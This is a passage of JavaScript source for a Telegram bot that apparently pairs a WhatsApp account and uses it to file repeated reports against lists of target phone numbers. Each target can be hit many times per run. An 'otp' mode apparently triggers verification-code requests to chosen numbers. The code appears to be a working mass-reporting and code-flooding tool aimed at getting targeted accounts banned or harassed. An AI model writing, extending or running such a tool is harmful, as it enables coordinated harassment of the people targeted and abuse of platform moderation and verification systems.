bot.action('otp', async (ctx) => { await ctx.answerCbQuery(); await askOtp(ctx); });
bot.action('status', async (ctx) => { await ctx.answerCbQuery(); await showStatus(ctx); });
bot.action('who', async (ctx) => { await ctx.answerCbQuery(); await showStatus(ctx); });
bot.action('unpair', async (ctx) => { await ctx.answerCbQuery('unpairing'); await unpair(ctx); });
bot.action('stop', async (ctx) => { await ctx.answerCbQuery('stopping'); await stopReports(ctx); });

bot.action(/^cnt:(\d+)$/, async (ctx) => {
  const chatId = String(ctx.chat.id);
  const targets = pendingTargets.get(chatId);
  if (!targets) return ctx.answerCbQuery('expired');
  const n = Number(ctx.match[1]);
  await ctx.answerCbQuery(`${n}×`);
  pendingTargets.delete(chatId);
  awaiting.delete(chatId);
  await runReports(bot, chatId, targets, n);
});

bot.action('cntcustom', async (ctx) => {
  await ctx.answerCbQuery();
  awaiting.set(String(ctx.chat.id), 'count');
  await ctx.reply(`✍️ Send a number between <b>1</b> and <b>${MAX_REPS}</b>.`, { parse_mode: 'HTML' });
});

bot.on('text', async (ctx) => {
  const chatId = String(ctx.chat.id);
  const mode = awaiting.get(chatId);
  if (!mode) return;

  if (mode === 'reporter') {
    const digits = normalize(ctx.message.text);
    if (!digits) return ctx.reply(`⚠️ Invalid number. Include country code.\n<code>+55 69 9377 1328</code>`, { parse_mode: 'HTML' });
    awaiting.delete(chatId);
    const pairMode = pendingMode.get(chatId) || 'code';
    await ctx.reply(`🔗 <b>${bold('PAIRING')}</b> <code>${fmt(digits)}</code>\n${DIV}\n${spin(0)} ${pairMode === 'qr' ? 'waiting for QR…' : 'requesting code…'}`, { parse_mode: 'HTML' });
    try { await connectReporter(bot, chatId, digits, pairMode); }
    catch (e) { await ctx.reply(`❌ ${e.message}`); }
    return;
  }

  if (mode === 'otp') {
    const digits = normalize(ctx.message.text);
    if (!digits) return ctx.reply('⚠️ Invalid number.', { parse_mode: 'HTML' });
    awaiting.delete(chatId);
    await requestOtp(bot, chatId, digits);
    return;
  }

  if (mode === 'count') {
    const targets = pendingTargets.get(chatId);
    if (!targets) return ctx.reply('ℹ️ Targets expired. Send /report.', { parse_mode: 'HTML' });
    const n = parseInt(ctx.message.text.replace(/\D/g, ''), 10);
    if (!n || n < 1 || n > MAX_REPS) return ctx.reply(`⚠️ Send a number between 1 and ${MAX_REPS}.`, { parse_mode: 'HTML' });
    if (targets.length * n > MAX_TOTAL) {
      return ctx.reply(`⚠️ ${targets.length} × ${n} = ${targets.length * n} exceeds ${MAX_TOTAL}. Use a lower count.`, { parse_mode: 'HTML' });
    }
    pendingTargets.delete(chatId);
    awaiting.delete(chatId);
    await runReports(bot, chatId, targets, n);
    return;
  }

  if (mode === 'target' || mode === 'check') {
    const raw = ctx.message.text.split(/[\s,;\n]+/).filter(Boolean);
    const targets = [...new Set(raw.map(normalize).filter(Boolean))];
    if (!targets.length) return ctx.reply(`⚠️ No valid number. International format required.\n<code>+1 415 555 0132</code>`, { parse_mode: 'HTML' });
    if (targets.length > MAX_BATCH) return ctx.reply(`⚠️ Max <b>${MAX_BATCH}</b> numbers per run. Send a shorter list.`, { parse_mode: 'HTML' });
    awaiting.delete(chatId);
    if (mode === 'check') return runChecks(bot, chatId, targets);
    return askCount(ctx, targets);
  }
});

bot.catch((err, ctx) => console.error('bot error:', ctx.update?.update_id, err.message));
const shutdown = () => { for (const s of [...sessions.values()]) try { s.sock?.end(undefined); } catch {} bot.stop('SIGINT'); };
process.once('SIGINT', shutdown);
process.once('SIGTERM', shutdown);

(async () => {
  try {
    const me = await bot.telegram.getMe();
    console.log(`authenticated as @${me.username}`);
  } catch (e) {
    console.error('token check failed:', e.description || e.message);
    process.exit(1);
  }
  await loadVersion();
  await bot.launch();
  console.log('online');
})();